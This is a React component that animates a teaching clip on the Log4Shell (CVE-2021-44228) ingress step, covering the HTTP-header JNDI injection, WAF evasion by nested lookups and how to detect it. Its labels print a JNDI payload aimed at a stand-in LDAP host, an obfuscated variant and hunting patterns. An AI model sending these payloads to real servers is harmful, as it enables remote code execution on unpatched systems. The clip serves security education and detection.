'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';

const FONT = 'ui-monospace, monospace';

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'An attacker embeds a JNDI lookup expression inside an ordinary HTTP header',
    story: 'A courier slides a parcel through the mailroom slot with a hidden command stamped right inside the return address.',
    technical: 'HTTP GET carries User-Agent or X-Api-Version containing ${jndi:ldap://198.51.100.44:1389/Exploit}.',
  },
  {
    id: 1,
    tag: '02',
    title: 'Nested Log4j expression obfuscation slips past naive static WAF regex filters',
    story: 'By spelling the forged command with folding tabs, the parcel glides past the front-door letter inspector.',
    technical: 'Payloads like ${${lower:j}ndi:${lower:l}dap://...} evade literal substring rules looking only for "${jndi:".',
  },
  {
    id: 2,
    tag: '03',
    title: 'The Java web application passes the untrusted header string directly into logger.info()',
    story: 'The mailroom clerk copies the return address verbatim onto the sorting ledger without sanitizing it.',
    technical: 'Spring/Tomcat request handler invokes org.apache.logging.log4j.Logger.info("UA=" + userAgent).',
  },
  {
    id: 3,
    tag: '04',
    title: 'Reverse-proxy access logs and WAF telemetry record the exact ingress JNDI probe',
    story: 'Security cameras at the loading dock preserve the forged shipping label before the parcel reaches the vault.',
    technical: 'Hunt HTTP logs for nested ${...} / lower: / base64: lookup syntax across all headers and query fields.',
  },
];

const CAMERAS = [
  { id: 'WIDE', transform: 'scale(1)' },
  { id: 'HTTP REQ', transform: 'scale(1.24) translate(102px, -18px)' },
  { id: 'WAF GATE', transform: 'scale(1.26) translate(-8px, -18px)' },
  { id: 'LOGGER', transform: 'scale(1.24) translate(-96px, -20px)' },
];

export function Log4jStep1IngressClip() {
  const build = useCallback(({ root, setBeat }: ClipTimelineApi) => {
    const q = (sel: string) => root.querySelectorAll(sel);
    const tl = gsap.timeline();

    tl.set(q('.l4s1-parcel'), { x: -42, opacity: 0.3 });
    tl.set(q('.l4s1-w1, .l4s1-w2'), { strokeDasharray: 220, strokeDashoffset: 220 });
    tl.set(q('.l4s1-mid'), { opacity: 0.28 });
    tl.set(q('.l4s1-obf'), { y: 14, opacity: 0 });
    tl.set(q('.l4s1-right'), { opacity: 0.28 });
    tl.set(q('.l4s1-log'), { scale: 0.92, opacity: 0, transformOrigin: 'center center' });
    tl.set(q('.l4s1-bar'), { opacity: 0.25, y: 12 });

    tl.addLabel('b0').call(() => setBeat(0), [], 'b0');
    tl.to(q('.l4s1-parcel'), { x: 0, opacity: 1, duration: clipPace.travel, ease: 'power2.out' }, 'b0');
    tl.to(q('.l4s1-w1'), { strokeDashoffset: 0, duration: clipPace.travel, ease: 'none' }, 'b0');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b1').call(() => setBeat(1), [], 'b1');
    tl.to(q('.l4s1-mid'), { opacity: 1, duration: 0.4, ease: 'power2.out' }, 'b1');
    tl.to(q('.l4s1-obf'), { y: 0, opacity: 1, stagger: 0.14, duration: clipPace.teach, ease: 'power2.out' }, 'b1+=0.1');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b2').call(() => setBeat(2), [], 'b2');
    tl.to(q('.l4s1-w2'), { strokeDashoffset: 0, duration: 0.72, ease: 'none' }, 'b2');
    tl.to(q('.l4s1-right'), { opacity: 1, duration: 0.4, ease: 'power2.out' }, 'b2+=0.18');
    tl.to(q('.l4s1-log'), { scale: 1, opacity: 1, duration: clipPace.teach, ease: 'back.out(1.4)' }, 'b2+=0.26');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b3').call(() => setBeat(3), [], 'b3');
    tl.to(q('.l4s1-bar'), { opacity: 1, y: 0, duration: clipPace.teach, ease: 'power2.out' }, 'b3');
    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage
      testId="technical-clip-log4j-step1"
      stageLabel="STEP #1"
      mitreId="T1190"
      beats={BEATS}
      cameras={CAMERAS}
      build={build}
    >
      <svg
        viewBox="0 0 1200 640"
        className="block h-full w-full"
        role="img"
        aria-label="Log4Shell CVE-2021-44228 HTTP header JNDI payload ingress bypassing naive WAF regex into Java logger.info"
      >
        <defs>
          <linearGradient id="l4s1-slate" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#1e293b" />
            <stop offset="100%" stopColor="#09111f" />
          </linearGradient>
          <linearGradient id="l4s1-crimson" x1="0" y1="0" x2="1" y2="0">
            <stop offset="0%" stopColor="#f43f5e" />
            <stop offset="100%" stopColor="#9f1239" />
          </linearGradient>
          <linearGradient id="l4s1-amber" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#fde68a" />
            <stop offset="100%" stopColor="#d97706" />
          </linearGradient>
        </defs>

        <FilmBackdrop prefix="l4s1" />

        <text x="28" y="30" fill="#94a3b8" fontSize="12" fontFamily={FONT} letterSpacing="0.12em">
          LOG4SHELL · CVE-2021-44228 HTTP HEADER JNDI INGRESS
        </text>
        <text x="1172" y="30" textAnchor="end" fill="#64748b" fontSize="12" fontFamily={FONT}>
          TCP/443 → JAVA WEB TIER
        </text>

        {/* Left Bay: Inbound HTTP Parcel */}
        <rect x="38" y="96" width="292" height="378" rx="16" fill="url(#l4s1-slate)" stroke="#f59e0b" strokeWidth="2.4" />
        <rect x="54" y="110" width="260" height="34" rx="6" fill="#451a03" stroke="#f59e0b" strokeWidth="1.2" />
        <text x="184" y="132" textAnchor="middle" fill="#fde68a" fontSize="12" fontWeight="700" fontFamily={FONT}>
          EXTERNAL PROBE · 203.0.113.91
        </text>

        <g transform="translate(56, 168)">
          <g className="l4s1-parcel">
            <rect x="0" y="0" width="256" height="148" rx="10" fill="#180710" stroke="url(#l4s1-amber)" strokeWidth="2.4" />
            <text x="128" y="28" textAnchor="middle" fill="#7dd3fc" fontSize="10.5" fontWeight="700" fontFamily={FONT}>
              GET /api/v1/login HTTP/1.1
            </text>
            <text x="128" y="54" textAnchor="middle" fill="#cbd5e1" fontSize="10" fontFamily={FONT}>
              Host: portal.corp.example
            </text>
            <rect x="12" y="68" width="232" height="64" rx="6" fill="#450a0a" stroke="#fb7185" strokeWidth="1.4" />
            <text x="128" y="92" textAnchor="middle" fill="#fde68a" fontSize="9.8" fontWeight="700" fontFamily={FONT}>
              X-Api-Version:
            </text>
            <text x="128" y="114" textAnchor="middle" fill="#fda4af" fontSize="9.6" fontWeight="700" fontFamily={FONT}>
              {'${jndi:ldap://198.51.100.44:1389/a}'}
            </text>
          </g>
        </g>

        <rect x="56" y="336" width="256" height="118" rx="10" fill="#0f172a" stroke="#475569" strokeWidth="1.6" />
        <text x="184" y="364" textAnchor="middle" fill="#fde68a" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
          ANY LOGGED FIELD IS AN ENTRY
        </text>
        <text x="184" y="390" textAnchor="middle" fill="#cbd5e1" fontSize="10" fontFamily={FONT}>
          User-Agent · X-Forwarded-For · Referer
        </text>
        <text x="184" y="414" textAnchor="middle" fill="#cbd5e1" fontSize="10" fontFamily={FONT}>
          Username forms &amp; JSON telemetry bodies
        </text>
        <text x="184" y="438" textAnchor="middle" fill="#fca5a5" fontSize="9.8" fontFamily={FONT}>
          Zero authentication required
        </text>

        {/* Connector 1 */}
        <line x1="332" y1="228" x2="396" y2="228" stroke="#334155" strokeWidth="10" strokeLinecap="round" />
        <line className="l4s1-w1" x1="334" y1="228" x2="394" y2="228" stroke="#f59e0b" strokeWidth="4.5" strokeDasharray="10 6" />

        {/* Center Bay: Obfuscation & WAF Gate */}
        <g transform="translate(398, 96)">
          <g className="l4s1-mid">
            <rect x="0" y="0" width="388" height="378" rx="16" fill="url(#l4s1-slate)" stroke="#f43f5e" strokeWidth="2.4" />
            <rect x="16" y="14" width="356" height="34" rx="6" fill="url(#l4s1-crimson)" stroke="#fecdd3" strokeWidth="1.2" />
            <text x="194" y="36" textAnchor="middle" fill="#fff1f2" fontSize="12" fontWeight="700" fontFamily={FONT}>
              WAF REGEX BYPASS · NESTED LOOKUPS
            </text>

            <g transform="translate(22, 68)">
              <g className="l4s1-obf">
                <rect x="0" y="0" width="344" height="84" rx="8" fill="#180710" stroke="#f43f5e" strokeWidth="1.8" />
                <text x="16" y="26" fill="#fda4af" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                  OBFUSCATED WIRE PAYLOAD
                </text>
                <text x="16" y="50" fill="#fde68a" fontSize="10.4" fontWeight="700" fontFamily={FONT}>
                  {'${${lower:j}ndi:${lower:l}dap://...}'}
                </text>
                <text x="16" y="72" fill="#94a3b8" fontSize="9.8" fontFamily={FONT}>
                  Static WAF rule &quot;contains jndi:ldap&quot; → MISS
                </text>
              </g>
            </g>

            <g transform="translate(22, 168)">
              <g className="l4s1-obf">
                <rect x="0" y="0" width="344" height="84" rx="8" fill="#081421" stroke="#38bdf8" strokeWidth="1.8" />
                <text x="16" y="26" fill="#7dd3fc" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                  LOG4J RECURSIVE EXPANSION
                </text>
                <text x="16" y="50" fill="#f8fafc" fontSize="10.4" fontWeight="700" fontFamily={FONT}>
                  {'${lower:j} → j   |   ${::-n} → n'}
                </text>
                <text x="16" y="72" fill="#86efac" fontSize="9.8" fontFamily={FONT}>
                  Resolves clean to jndi:ldap inside StrSubstitutor
                </text>
              </g>
            </g>

            <rect x="22" y="272" width="344" height="88" rx="8" fill="#1e293b" stroke="#64748b" />
            <text x="194" y="300" textAnchor="middle" fill="#fde68a" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
              WAF LIMITATION LESSON
            </text>
            <text x="194" y="324" textAnchor="middle" fill="#cbd5e1" fontSize="10" fontFamily={FONT}>
              Regex edge filters are temporary triage only
            </text>
            <text x="194" y="346" textAnchor="middle" fill="#cbd5e1" fontSize="10" fontFamily={FONT}>
              Patching Log4j2 eliminates evaluation entirely
            </text>
          </g>
        </g>

        {/* Connector 2 */}
        <line x1="788" y1="228" x2="852" y2="228" stroke="#334155" strokeWidth="10" strokeLinecap="round" />
        <line className="l4s1-w2" x1="790" y1="228" x2="850" y2="228" stroke="#f43f5e" strokeWidth="4.5" strokeDasharray="10 6" />

        {/* Right Bay: Vulnerable Java Logger */}
        <g transform="translate(854, 96)">
          <g className="l4s1-right">
            <rect x="0" y="0" width="308" height="378" rx="16" fill="url(#l4s1-slate)" stroke="#38bdf8" strokeWidth="2.4" />
            <rect x="16" y="14" width="276" height="34" rx="6" fill="#0c4a6e" stroke="#38bdf8" strokeWidth="1.2" />
            <text x="154" y="36" textAnchor="middle" fill="#bae6fd" fontSize="12" fontWeight="700" fontFamily={FONT}>
              JAVA APP · LOG4J 2.14.1
            </text>

            <g transform="translate(20, 74)">
              <g className="l4s1-log">
                <rect x="0" y="0" width="268" height="148" rx="10" fill="#081421" stroke="#38bdf8" strokeWidth="2.2" />
                <text x="134" y="30" textAnchor="middle" fill="#7dd3fc" fontSize="11.2" fontWeight="700" fontFamily={FONT}>
                  logger.info(headerValue)
                </text>
                <text x="134" y="58" textAnchor="middle" fill="#fde68a" fontSize="10.2" fontFamily={FONT}>
                  formatMsgNoLookups = false
                </text>
                <text x="134" y="84" textAnchor="middle" fill="#fda4af" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                  MessagePatternConverter ACTIVE
                </text>
                <text x="134" y="110" textAnchor="middle" fill="#cbd5e1" fontSize="9.8" fontFamily={FONT}>
                  Treating log text as executable template
                </text>
                <text x="134" y="132" textAnchor="middle" fill="#94a3b8" fontSize="9.5" fontFamily={FONT}>
                  Hands off to Interpolator → JndiLookup
                </text>
              </g>
            </g>

            <rect x="20" y="244" width="268" height="114" rx="10" fill="#052e16" stroke="#22c55e" strokeWidth="1.8" />
            <text x="154" y="272" textAnchor="middle" fill="#86efac" fontSize="11.2" fontWeight="700" fontFamily={FONT}>
              INGRESS HUNT ARTIFACTS
            </text>
            <text x="154" y="298" textAnchor="middle" fill="#f8fafc" fontSize="10" fontFamily={FONT}>
              Reverse proxy &amp; load balancer logs
            </text>
            <text x="154" y="320" textAnchor="middle" fill="#fde68a" fontSize="10" fontFamily={FONT}>
              Look for &apos;${'{'}&apos; + &apos;jndi&apos; / &apos;lower:&apos;
            </text>
            <text x="154" y="342" textAnchor="middle" fill="#cbd5e1" fontSize="9.8" fontFamily={FONT}>
              Correlate source IP with outbound LDAP
            </text>
          </g>
        </g>

        {/* Bottom SIEM Rule Bar */}
        <g transform="translate(88, 506)">
          <g className="l4s1-bar">
            <rect x="0" y="0" width="1024" height="90" rx="12" fill="#1e1b4b" stroke="#818cf8" strokeWidth="2.4" />
            <rect x="18" y="18" width="158" height="54" rx="8" fill="#312e81" stroke="#a5b4fc" strokeWidth="1.6" />
            <text x="97" y="42" textAnchor="middle" fill="#e0e7ff" fontSize="12" fontWeight="700" fontFamily={FONT}>
              JNDI INGRESS
            </text>
            <text x="97" y="60" textAnchor="middle" fill="#fde68a" fontSize="10" fontFamily={FONT}>
              MITRE T1190
            </text>
            <text x="198" y="40" fill="#e0e7ff" fontSize="13.5" fontWeight="700" fontFamily={FONT}>
              DETECTION RULE: Hunt HTTP headers and bodies for nested Log4j lookup expressions across proxies
            </text>
            <text x="198" y="66" fill="#fde68a" fontSize="11.5" fontFamily={FONT}>
              A single unauthenticated HTTP header reaches Log4j2 StrSubstitutor whenever user input is logged
            </text>
          </g>
        </g>
      </svg>
    </AnimeClipStage>
  );
}
